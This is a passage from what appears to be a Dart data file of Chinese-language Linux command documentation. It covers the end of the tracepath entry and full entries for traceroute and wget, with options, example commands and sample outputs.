 2:  no reply
 3:  8.8.8.8                                              12.345ms reached
     Resume: pmtu 1500 hops 3 back 3
```

第 2 跳没有回应，但第 3 跳仍能到达，说明这只是该设备不响应探测，链路本身是通的。

**先确认连通再追踪**

可先用 ping 确认目标在线，再用 tracepath 看路径。

```bash
ping -c 2 8.8.8.8 && tracepath 8.8.8.8
```

输出：

```
PING 8.8.8.8 (8.8.8.8) 56(84) bytes of data.
64 bytes from 8.8.8.8: icmp_seq=1 ttl=117 time=12.1 ms
64 bytes from 8.8.8.8: icmp_seq=2 ttl=117 time=11.8 ms

--- 8.8.8.8 ping statistics ---
2 packets transmitted, 2 received, 0% packet loss, time 1001ms
rtt min/avg/max/mdev = 11.800/11.950/12.100/0.150 ms
 1?: [LOCALHOST]                      pmtu 1500
 1:  192.168.1.1                                            1.234ms 
 2:  10.0.0.1                                               8.234ms 
 3:  8.8.8.8                                              12.345ms reached
     Resume: pmtu 1500 hops 3 back 3
```

用 && 串起来，只有 ping 成功才继续追踪，避免对不通的目标做无用探测。

**定位大包丢弃的位置**

结合 -l 设置大包，找出路径上 MTU 的瓶颈。

```bash
tracepath -l 2000 8.8.8.8
```

输出：

```
 1?: [LOCALHOST]                      pmtu 1500
 1:  192.168.1.1                                            1.234ms 
 1:  192.168.1.1                                            1.123ms pmtu 1400
 2:  10.0.0.1                                               8.234ms 
 3:  8.8.8.8                                              12.345ms reached
     Resume: pmtu 1400 hops 3 back 3
```

即使从 2000 字节的大包开始，tracepath 也会逐步下调并在第 1 跳后把 pmtu 收敛到 1400，说明瓶颈就在这一跳之后。

**普通用户直接运行**

无需任何提权即可使用，这是 tracepath 相比 traceroute 的显著优势。

```bash
tracepath 192.168.1.1
```

输出：

```
 1?: [LOCALHOST]                      pmtu 1500
 1:  192.168.1.1                                            0.823ms 
 1:  192.168.1.1                                            0.945ms reached
     Resume: pmtu 1500 hops 1 back 1
```

目标就在同一局域网，1 跳直达，普通用户无需 sudo 就能得到完整结果。''',
  ),
  LinuxCommand(
    name: 'traceroute',
    category: CategoryId.network,
    function: '探测数据包从本机到目标所经过的路由路径',
    basicUsage: '''```bash
traceroute [选项] 目标主机
```

traceroute 用来看清一个数据包从本机出发到达目标主机，途中到底经过了哪些路由器。它给出的不是一条抽象的路径，而是每一跳的 IP 地址或主机名，以及到这一跳的往返时间，因此在排查网络绕路、定位卡顿或丢包发生在哪一段时非常有用。最直接的用法是 traceroute www.example.com，它会逐跳打印结果，直到到达目标或达到最大跳数。

它的原理很巧妙：先发出 TTL 等于 1 的探测包，第一跳路由器把 TTL 减到 0 后丢弃该包，并回送一个 ICMP 超时报文，于是 traceroute 就知道了第一跳是谁；接着把 TTL 加 1 重复，第二跳路由器也会被"逼"着回送超时报文，如此逐跳递增，直到包真正到达目标。每一跳默认发三个探测包，所以输出里一行会出现三个往返时间，分别对应三次探测。某一列显示星号，表示这次探测没有收到回应，可能是路由器太忙、被防火墙过滤，或干脆不回复 ICMP 报文，连续出现星号不一定代表链路中断。

探测包默认使用 UDP 报文，发往一个很高的、通常没人监听的端口，这样目标主机会回送"端口不可达"的 ICMP 报文，traceroute 便知道已经到达终点。因为需要自己构造特殊报文并接收原始的 ICMP 回应，traceroute 通常需要 root 权限，或者以 setuid 方式安装、被授予 CAP_NET_RAW 能力，普通用户直接运行往往会收到权限不足的提示。它和 tracepath 功能相近，但 traceroute 选项更丰富、可定制探测协议；tracepath 则无需特权且能自动探测路径 MTU，功能更少但更安全。''',
    options: '''- `-n`：直接用数字 IP 显示每一跳，不做反向 DNS 解析。当 DNS 服务器不可用或解析缓慢时，加上 -n 能显著加快输出，例如 traceroute -n 8.8.8.8。

- `-m 跳数`：设置探测的最大跳数，也就是 TTL 的上限，默认是 30。目标较远、中间经过很多路由器时可以适当调大，例如 traceroute -m 64 host；网络结构简单时调小可以更快结束。

- `-q 次数`：设置每一跳发送的探测包数量，默认是 3，对应输出里的三列时间。调大可以提高统计可靠性，调小则加快速度，例如 traceroute -q 1 host 每跳只发一个包。

- `-w 秒数`：设置等待每个探测应答的时间，单位是秒。网络延迟高或对端响应慢时可以调大，避免因等待超时而把正常跳误判成星号，例如 traceroute -w 3 host。

- `-p 端口`：设置探测使用的目标 UDP 端口号，默认是 33434。traceroute 会从该端口开始，为同一跳的多个探测包依次递增端口，例如 traceroute -p 40000 host；防火墙常按端口过滤，换端口有时能绕过限制。

- `-I`：使用 ICMP 回显请求代替 UDP 作为探测包。当路径上的设备过滤 UDP 时，ICMP 模式往往还能正常工作；由于要构造原始 ICMP 报文，这个模式通常需要 root 权限。

- `-T`：使用 TCP SYN 报文作为探测。它向目标端口发起 TCP 握手，对开放端口会收到回应，适合在只允许 TCP 的环境里使用，也常被用来探测防火墙对特定端口的策略，例如 traceroute -T -p 80 host。

- `-U`：使用 UDP 作为探测协议，这也是默认行为。显式写出来多用于与其他模式对照或在脚本中明确意图。

- `-F`：给探测包设置 IP 不分片标志，用于探测路径上的 MTU 限制。配合较大的包可以找出路径中哪一段 MTU 过小，导致大包无法通过。

- `-s 源地址`：指定探测包的源 IP 地址，必须是本机某个接口上的地址。多网卡主机上用来验证从特定出口出发的路径，例如 traceroute -s 192.168.1.100 8.8.8.8。

- `-f 起始跳`：指定从第几跳开始探测，而不是从默认的第 1 跳开始。已经知道前面几跳、只想观察后段路径时很有用，例如 traceroute -f 5 host 会从第 5 跳打印起。

- `-g 网关`：让探测包经过指定的网关，使用宽松源路由。用于强制流量走某条特定路径进行验证，但现代网络里很多路由器会丢弃带源路由选项的包，因此常常看不到效果。

- `--mtu`：使用接近 MTU 大小的探测包来发现路径 MTU，输出会附带 pmtu 信息。它可以帮助定位因 MTU 不匹配导致的大包不通问题，例如 traceroute --mtu host。''',
    examples: '''**探测到目标的完整路径**

最典型的用法是打印逐跳路径，从每一跳的地址和时间判断数据走向。

```bash
traceroute www.example.com
```

输出：

```
traceroute to www.example.com (93.184.216.34), 30 hops max, 60 byte packets
 1  192.168.1.1 (192.168.1.1)  1.234 ms  1.123 ms  1.045 ms
 2  10.0.0.1 (10.0.0.1)  8.234 ms  8.123 ms  8.045 ms
 3  * * *
 4  93.184.216.34 (93.184.216.34)  12.345 ms  12.123 ms  11.987 ms
```

逐行说明：首行显示目标域名解析出的 IP、最大跳数 30 和探测包大小 60 字节。之后每行开头是跳数序号，接着是该跳路由器的主机名和 IP（括号里是 IP），最后三列是三次探测的往返时间，单位为毫秒。第 3 行的三个星号表示连续三次探测都没收到应答，常见原因是该路由器不回复 ICMP 超时报文或对其做了限速，并不等于链路断开；第 4 行到达目标地址，说明全程共经过四跳。注意跳数序号对应的是 TTL 递增的次数，不是中间设备的严格数量。

**不解析主机名加快输出**

用 -n 只显示 IP，避免每一跳都做反向 DNS 解析。

```bash
traceroute -n 8.8.8.8
```

输出：

```
traceroute to 8.8.8.8 (8.8.8.8), 30 hops max, 60 byte packets
 1  192.168.1.1  1.123 ms  1.045 ms  0.987 ms
 2  10.0.0.1  7.882 ms  7.654 ms  7.501 ms
 3  72.14.214.66  11.234 ms  11.012 ms  10.876 ms
 4  8.8.8.8  12.345 ms  12.123 ms  11.987 ms
```

输出里括号内外的地址不再重复显示主机名，速度更快，适合脚本处理。

**限制最大跳数**

用 -m 10 把探测范围限制在 10 跳以内。

```bash
traceroute -m 10 www.example.com
```

输出：

```
traceroute to www.example.com (93.184.216.34), 10 hops max, 60 byte packets
 1  192.168.1.1 (192.168.1.1)  1.123 ms  1.045 ms  0.987 ms
 2  10.0.0.1 (10.0.0.1)  8.234 ms  8.123 ms  8.045 ms
 3  93.184.216.34 (93.184.216.34)  12.345 ms  12.123 ms  11.987 ms
```

首行的 10 hops max 表明最多探测 10 跳，若 10 跳还没到目标就会停止。

**减少每跳的探测次数**

用 -q 1 让每跳只发一个包，加快探测速度。

```bash
traceroute -q 1 8.8.8.8
```

输出：

```
traceroute to 8.8.8.8 (8.8.8.8), 30 hops max, 60 byte packets
 1  192.168.1.1 (192.168.1.1)  1.123 ms
 2  10.0.0.1 (10.0.0.1)  7.882 ms
 3  8.8.8.8 (8.8.8.8)  12.345 ms
```

每行只剩一列时间，结果更简洁，但少了多次探测的对照，可靠性略低。

**放宽等待时间**

用 -w 3 把每跳的等待时间延长到 3 秒，减少误判星号。

```bash
traceroute -w 3 8.8.8.8
```

输出：

```
traceroute to 8.8.8.8 (8.8.8.8), 30 hops max, 60 byte packets
 1  192.168.1.1 (192.168.1.1)  1.234 ms  1.123 ms  1.045 ms
 2  10.0.0.1 (10.0.0.1)  8.234 ms  8.123 ms  8.045 ms
 3  * 10.0.0.2 (10.0.0.2)  9.012 ms *
 4  8.8.8.8 (8.8.8.8)  12.345 ms  12.123 ms  11.987 ms
```

第 3 行有一次超时、一次成功、又一次超时，说明该跳响应不稳定，延长等待后至少拿到了部分结果。

**指定探测端口**

用 -p 40000 改用 40000 作为起始 UDP 端口。

```bash
traceroute -p 40000 8.8.8.8
```

输出：

```
traceroute to 8.8.8.8 (8.8.8.8), 30 hops max, 60 byte packets
 1  192.168.1.1 (192.168.1.1)  1.123 ms  1.045 ms  0.987 ms
 2  10.0.0.1 (10.0.0.1)  7.882 ms  7.654 ms  7.501 ms
 3  8.8.8.8 (8.8.8.8)  12.345 ms  12.123 ms  11.987 ms
```

输出格式不变，区别是实际探测报文发往的端口改了，可用于绕过基于默认端口的过滤。

**使用 ICMP 模式探测**

用 -I 改用 ICMP 回显请求，适合 UDP 被过滤的网络。

```bash
sudo traceroute -I 8.8.8.8
```

输出：

```
traceroute to 8.8.8.8 (8.8.8.8), 30 hops max, 60 byte packets
 1  192.168.1.1 (192.168.1.1)  1.234 ms  1.123 ms  1.045 ms
 2  10.0.0.1 (10.0.0.1)  7.882 ms  7.654 ms  7.501 ms
 3  8.8.8.8 (8.8.8.8)  12.345 ms  12.123 ms  11.987 ms
```

因为要构造原始 ICMP 报文，这个模式通常需要 root 权限。

**使用 TCP SYN 模式探测**

用 -T 配合 -p 80，向目标的 80 端口发起 TCP 探测。

```bash
sudo traceroute -T -p 80 www.example.com
```

输出：

```
traceroute to www.example.com (93.184.216.34), 30 hops max, 60 byte packets
 1  192.168.1.1 (192.168.1.1)  1.123 ms  1.045 ms  0.987 ms
 2  10.0.0.1 (10.0.0.1)  8.234 ms  8.123 ms  8.045 ms
 3  93.184.216.34 (93.184.216.34)  12.345 ms  12.123 ms  11.987 ms
```

TCP 模式在只允许 TCP 流量的环境里特别有用，也能顺便看出防火墙是否放行目标端口。

**显式使用 UDP 模式**

用 -U 明确指定 UDP 探测，强调这是默认行为。

```bash
traceroute -U 8.8.8.8
```

输出：

```
traceroute to 8.8.8.8 (8.8.8.8), 30 hops max, 60 byte packets
 1  192.168.1.1 (192.168.1.1)  1.123 ms  1.045 ms  0.987 ms
 2  10.0.0.1 (10.0.0.1)  7.882 ms  7.654 ms  7.501 ms
 3  8.8.8.8 (8.8.8.8)  12.345 ms  12.123 ms  11.987 ms
```

输出与默认模式相同，适合在需要明确协议语义的脚本里使用。

**设置不分片标志**

用 -F 给探测包加上不分片标志，探测路径上的 MTU 限制。

```bash
traceroute -F 8.8.8.8
```

输出：

```
traceroute to 8.8.8.8 (8.8.8.8), 30 hops max, 60 byte packets
 1  192.168.1.1 (192.168.1.1)  1.123 ms  1.045 ms  0.987 ms
 2  10.0.0.1 (10.0.0.1)  7.882 ms  7.654 ms  7.501 ms
 3  8.8.8.8 (8.8.8.8)  12.345 ms  12.123 ms  11.987 ms
```

若路径某段 MTU 过小，带不分片标志的大包会在那里被丢弃，从而暴露问题位置。

**指定源地址**

用 -s 指定本机某个接口的 IP 作为源地址。

```bash
traceroute -s 192.168.1.100 8.8.8.8
```

输出：

```
traceroute to 8.8.8.8 (8.8.8.8) from 192.168.1.100, 30 hops max, 60 byte packets
 1  192.168.1.1 (192.168.1.1)  1.123 ms  1.045 ms  0.987 ms
 2  10.0.0.1 (10.0.0.1)  7.882 ms  7.654 ms  7.501 ms
 3  8.8.8.8 (8.8.8.8)  12.345 ms  12.123 ms  11.987 ms
```

首行会标注 from 后面的源地址，表明探测从指定接口发出。

**从指定跳开始探测**

用 -f 5 跳过前几跳，直接从第 5 跳开始打印。

```bash
traceroute -f 5 8.8.8.8
```

输出：

```
traceroute to 8.8.8.8 (8.8.8.8), 30 hops max, 60 byte packets
 5  72.14.214.66 (72.14.214.66)  11.234 ms  11.012 ms  10.876 ms
 6  8.8.8.8 (8.8.8.8)  12.345 ms  12.123 ms  11.987 ms
```

跳数序号从 5 开始，适合在已经摸清前几跳后聚焦后段路径。

**经过指定网关**

用 -g 让探测包路由经过指定的网关。

```bash
traceroute -g 192.168.1.254 8.8.8.8
```

输出：

```
traceroute to 8.8.8.8 (8.8.8.8), 30 hops max, 60 byte packets
 1  192.168.1.254 (192.168.1.254)  1.123 ms  1.045 ms  0.987 ms
 2  10.0.0.1 (10.0.0.1)  7.882 ms  7.654 ms  7.501 ms
 3  8.8.8.8 (8.8.8.8)  12.345 ms  12.123 ms  11.987 ms
```

注意很多现代路由器会丢弃带源路由选项的包，这个选项在很多网络里看不到效果。

**探测路径 MTU**

用 --mtu 在逐跳探测的同时发现路径 MTU。

```bash
traceroute --mtu www.example.com
```

输出：

```
traceroute to www.example.com (93.184.216.34), 30 hops max, 65000 byte packets
 1  192.168.1.1 (192.168.1.1)  1.234 ms F=1500  1.123 ms  1.045 ms
 2  10.0.0.1 (10.0.0.1)  F=1500  8.234 ms  8.123 ms
 3  93.184.216.34 (93.184.216.34)  12.345 ms  12.123 ms  11.987 ms
```

F=1500 表示在该跳探测到的转发 MTU 为 1500 字节，首行的 65000 byte packets 说明探测包大小是动态可变的；这个选项对定位大包不通的问题很有帮助。

**定位链路丢包点**

结合 -n 与 -q 5，增加每跳探测次数以找出哪里开始丢包。

```bash
traceroute -n -q 5 8.8.8.8
```

输出：

```
traceroute to 8.8.8.8 (8.8.8.8), 30 hops max, 60 byte packets
 1  192.168.1.1  1.123 ms  1.045 ms  0.987 ms  1.012 ms  0.998 ms
 2  10.0.0.1  7.882 ms  7.654 ms  7.501 ms  7.601 ms  7.550 ms
 3  * * * * *
 4  8.8.8.8  12.345 ms  12.123 ms  11.987 ms  12.001 ms  12.100 ms
```

第 3 跳五次全超时，但第 4 跳仍能正常到达，说明该跳只是不响应 ICMP 超时报文，并非链路中断；若某一跳开始出现星号且后续全部不可达，则丢包或故障很可能就发生在那一跳附近。''',
  ),
  LinuxCommand(
    name: 'wget',
    category: CategoryId.network,
    function: '在命令行按 URL 下载文件并支持递归抓取整个站点',
    basicUsage: '''```bash
wget [选项] <URL>...
```

wget 是一个专心做下载的命令行工具。给它一个或多个 URL，它会连上服务器、发起请求、把响应内容保存成磁盘文件，整个过程都在终端里有清晰的进度提示。最典型的用法是 `wget http://example.com/file.zip`，它会在当前目录生成同名文件，一边下载一边刷新进度条，结束后告诉你花了多少时间、平均速度多快、文件多大。

它比简单的"取回一个文件"强在递归和续传。递归模式下，wget 会顺着页面里的链接一层层抓取，把整个目录甚至整站镜像到本地，还能只保留指定类型的文件、跳过上级目录、把页面依赖的图片和样式表一并下下来。断点续传则是它的招牌能力：网络中断后重新执行同一个命令，它会从已下载的位置接着传，而不是从头再来，这对大文件非常实用。

wget 默认把下载内容和运行状态分开处理：文件写到当前目录，进度和日志写到标准错误。它会自动按服务器给的名字保存，也允许你用 -O 指定文件名。遇到暂时性失败时，它默认会重试若干次；遇到 404 这类永久错误则不会傻等。它支持 HTTP、HTTPS、FTP 以及通过代理访问，对 HTTPS 会校验证书，必要时可用 --no-check-certificate 放宽（仅限测试）。

使用中要注意几点。一是 wget 默认不覆盖同名文件，重复下载时会生成 `file.zip.1`、`file.zip.2` 这样的副本，想覆盖需加 -O 或 -nc 反向控制。二是递归下载可能给对方服务器带来压力，应当配合 --wait、--limit-rate 控制节奏，并遵守站点的 robots.txt。三是它和 curl 定位不同：wget 以"把资源保存到磁盘、批量抓取"见长，自动续传和镜像是内置能力，语法也更简单；curl 则以"把数据送到标准输出、灵活构造各种请求"见长，更适合调试 API 和脚本里处理响应。两者各有侧重，按是否需要保存和递归来选择即可。''',
    options: '''- `-O <文件>` / `--output-document=<文件>`：把下载内容写到指定文件，相当于自定义保存名。注意 wget 这里是大写 -O，和 curl 的小写 -o 含义不同；下载单个文件时常用它来改名。

- `-o <文件>` / `--output-file=<文件>`：把进度和日志信息写入文件，而不是打印到终端。长跑的批量任务常用它留档，便于事后排查。

- `-q` / `--quiet`：静默模式，不输出任何进度和提示。适合在脚本里安静地下载，但出错时也没有反馈，调试阶段不建议用。

- `-c` / `--continue`：断点续传。文件已存在时， wget 会发送 Range 请求从上次中断处继续下载，而不是重新获取整个文件。服务器需支持 Range 请求才能生效。

- `-r` / `--recursive`：开启递归下载，顺着链接抓取下级页面和文件。常配合 `-l` 限制层数、`-np` 限制不越级，以免抓到失控。

- `-l <层数>` / `--level=<层数>`：限制递归深度，`-l 1` 只抓当前页直接引用的资源，`-l inf` 表示不限制深度。

- `-np` / `--no-parent`：递归时不要追溯到父目录。它保证抓取范围局限在指定路径下，避免顺着 `../` 链接爬到站点其他区域。

- `-p` / `--page-requisites`：下载显示一个网页所需的全部资源，包括图片、CSS、脚本等，让页面能离线完整打开。常与 -k 搭配。

- `-k` / `--convert-links`：下载完成后把页面里的链接改写成指向本地文件，使离线浏览时链接仍可用。它通常在递归抓取结束后执行一次转换。

- `-A <后缀列表>` / `--accept=<后缀列表>`：只下载符合指定后缀的文件，多个用逗号分隔，例如 `-A "*.html,*.jpg"`。常与 -r 配合做过滤。

- `-R <后缀列表>` / `--reject=<后缀列表>`：与 -A 相反，排除指定后缀的文件不下载，例如 `-R "*.gif,*.zip"`。

- `--limit-rate=<速率>`：限制下载速度，如 `--limit-rate=200k`、`--limit-rate=1m`。单位 k 表示 KB/s，m 表示 MB/s，用来给服务器留带宽或控制节奏。

- `-t <次数>` / `--tries=<次数>`：设置重试次数。默认是 20 次，对偶尔失败的连接会自动重来；设为 1 表示只尝试一次。

- `-T <秒>` / `--timeout=<秒>`：设置网络超时，等价于同时设定连接、读取和 DNS 超时。它避免任务卡在长时间无响应的服务器上。

- `--no-check-certificate`：跳过 HTTPS 证书校验，用于连接自签名或过期证书的站点。放弃校验有中间人风险，仅应在可信测试环境使用。

- `--user-agent=<字符串>` / `-U`：设置 User-Agent 头。有些站点会拒绝 wget 的默认标识，伪装成浏览器可绕过这类限制。

- `--spider`：蜘蛛模式，只检查 URL 是否可达、链接是否有效，不真正下载内容。常配合 `--spider --server-response` 看服务器响应。

- `-i <文件>` / `--input-file=<文件>`：从文件中读取 URL 列表批量下载，文件中每行一个地址。适合批量任务，也可用 `-i -` 从标准输入读。

- `--mirror`：镜像模式，等价于 `-r -N -l inf --no-remove-listing` 的快捷方式，用于完整镜像一个站点，会保留文件时间戳并递归抓取全部层级。

- `-N` / `--timestamping`：仅当远程文件比本地新时才下载，用时间戳判断，避免重复抓取未变化的内容。

- `-nc` / `--no-clobber`：不覆盖已存在的同名文件，这与默认的"另存为 .1"行为相反，适合增量更新时保留原文件。

- `-w <秒>` / `--wait=<秒>`：两次下载之间等待指定秒数，配合递归抓取能给服务器降负载；`--random-wait` 则在此基础上加入随机抖动。

- `--user=<用户>` / `--password=<密码>`：提供 HTTP 或 FTP 认证凭据。为避免密码出现在命令行，可放进 `.wgetrc` 或用交互提示。''',
    examples: '''**下载单个文件并观察进度输出**

最基础的用法，wget 会把文件存到当前目录并实时显示进度。

```bash
wget http://example.com/file.zip
```

输出：

```
--2024-01-15 10:30:00--  http://example.com/file.zip
Resolving example.com (example.com)... 93.184.216.34
Connecting to example.com (example.com)|93.184.216.34|:80... connected.
HTTP request sent, awaiting response... 200 OK
Length: 1048576 (1.0M) [application/zip]
Saving to: \u0027file.zip\u0027

file.zip            100%[===================>]   1.00M  --.-KB/s    in 0.1s    

2024-01-15 10:30:01 (10.2 MB/s) - \u0027file.zip\u0027 saved [1048576/1048576]
```

逐行解释：第一行给出开始时间和要下载的 URL；`Resolving` 显示 DNS 解析得到的 IP；`Connecting` 显示 TCP 连接是否成功。`HTTP request sent, awaiting response... 200 OK` 表示请求已发出且服务器返回 200；`Length` 给出文件字节数、易读大小和 MIME 类型；`Saving to` 是保存路径。进度行依次是文件名、完成百分比、ASCII 进度条、已下载大小、实时速度和已用时间。最后一行是结束时间、平均速度，以及保存结果和总字节数。

**下载时自定义保存文件名**

用 -O 指定输出文件名，而不是沿用服务器给的名字。

```bash
wget -O myfile.zip http://example.com/file.zip
```

输出末尾：

```
2024-01-15 10:31:02 (9.8 MB/s) - \u0027myfile.zip\u0027 saved [1048576/1048576]
```

文件被保存为 myfile.zip。要注意 -O 会覆盖同名文件，若不想覆盖请改用默认命名。

**把下载日志写入文件**

用 -o 把进度信息存到日志文件，终端不再显示。

```bash
wget -o download.log http://example.com/file.zip
tail -n 3 download.log
```

输出：

```
Length: 1048576 (1.0M) [application/zip]
Saving to: \u0027file.zip\u0027
2024-01-15 10:32:10 (11.3 MB/s) - \u0027file.zip\u0027 saved [1048576/1048576]
```

**静默下载不输出任何信息**

用 -q 让命令保持安静，只留文件落地。

```bash
wget -q http://example.com/file.zip
ls -l file.zip
```

输出：

```
-rw-r--r-- 1 user user 1048576 Jan 15 10:33 file.zip
```

终端看不到 wget 的任何提示，适合写进不需要日志的脚本。

**断点续传大文件**

用 -c 从中断处继续，避免重新下载整个文件。

```bash
wget -c http://example.com/bigfile.iso
```

输出开头会出现：

```
HTTP request sent, awaiting response... 206 Partial Content
Length: 104857600 (100M), 52428800 (50M) remaining [application/octet-stream]
```

206 和 remaining 表明服务器接受 Range 请求，只传输剩余的 50M。若服务器不支持续传，wget 会退回完整下载。

**递归下载一个目录**

用 -r 抓取页面及其链接的下级内容。

```bash
wget -r http://example.com/docs/
```

wget 会创建 example.com/docs 目录，把抓到的文件按站点路径存进去。递归时务必配合 -l 限制深度，否则可能抓走大量无关内容。

**递归时不访问上级目录**

加 -np 把抓取范围锁在指定路径内。

```bash
wget -r -np -l 2 http://example.com/docs/
```

即使页面里有指向 `../` 或站点其他目录的链接，wget 也不会跟过去，只下载 docs 及其子目录中的内容。

**下载完整页面所需的全部资源**

用 -p 把图片、样式表等依赖一起抓下来，便于离线查看。

```bash
wget -p http://example.com/article.html
```

执行后会生成 example.com 目录，里面除了 article.html，还有它引用的图片和 CSS 文件。

**把页面链接改成本地路径**

用 -k 转换链接，让下载下来的页面在离线状态下也能正常点击跳转。

```bash
wget -p -k http://example.com/article.html
```

转换后页面里的 `href="http://example.com/other.html"` 会变成指向本地 `other.html` 的相对路径。

**镜像整个站点**

--mirror 是完整镜像的快捷方式，递归全部层级并保留时间戳。

```bash
wget --mirror -p --convert-links -P backup http://example.com/
```

-P backup 指定保存根目录，最终 backup/example.com 下就是整站的离线副本。对线上站点使用镜像要给服务器足够尊重，配合 --wait 或 --limit-rate。

**只下载指定类型的文件**

用 -A 配合 -r 做后缀过滤，例如只要图片和 PDF。

```bash
wget -r -l 2 -A "*.jpg,*.png,*.pdf" http://example.com/assets/
```

抓下来的只有符合后缀的文件，HTML 等其他内容会被忽略。注意 -A 匹配的是 URL 路径末尾，通配符要写全。

**排除指定类型的文件**

用 -R 把不想下载的后缀排除掉。

```bash
wget -r -R "*.gif,*.zip" http://example.com/files/
```

所有 .gif 和 .zip 文件都会被跳过，其余正常下载。-A 与 -R 同时使用时，-R 优先。

**限速下载避免占满带宽**

用 --limit-rate 把速度压在指定范围内。

```bash
wget --limit-rate=200k http://example.com/bigfile.iso
```

进度行里的速度会稳定在 200 KB/s 左右，下载时间相应变长，但不会影响同一网络里的其他任务。

**控制重试次数和超时**

-t 限制重试，-T 限制等待时间，避免任务无限拖延。

```bash
wget -t 3 -T 15 http://example.com/file.zip
```

最多重试 3 次，单次网络操作超过 15 秒即放弃。相比默认 20 次重试，这样失败时能更快给出结果。

**跳过证书校验下载**

--no-check-certificate 用于连接证书不受信任的 HTTPS 站点。

```bash
wget --no-check-certificate https://self-signed.example.com/file.zip
```

能正常下载，但由于没有校验证书，无法确认服务器真实性，只应在测试环境使用。

**用蜘蛛模式检查链接是否可达**

--spider 只发请求不下载正文，适合批量检测 URL 有效性。

```bash
wget --spider http://example.com/page.html
```

输出：

```
Spider mode enabled. Check if remote file exists.
--2024-01-15 10:40:00--  http://example.com/page.html
HTTP request sent, awaiting response... 200 OK
Length: 1256 [text/html]
Remote file exists and could contain further links,
but recursion is not enabled -- not retrieving.
```

最后几行说明资源存在，但因为没开递归所以不抓取内容。

**从文件中批量下载多个地址**

用 -i 读取 URL 清单，一次抓完所有链接。

```bash
wget -i urllist.txt
```

urllist.txt 中每行一个 URL：

```
http://example.com/a.zip
http://example.com/b.zip
http://example.com/c.zip
```

wget 会依次下载这三个文件。结合 -q 和 -o 可以做成无人值守的批量抓取脚本。''',
  ),
];
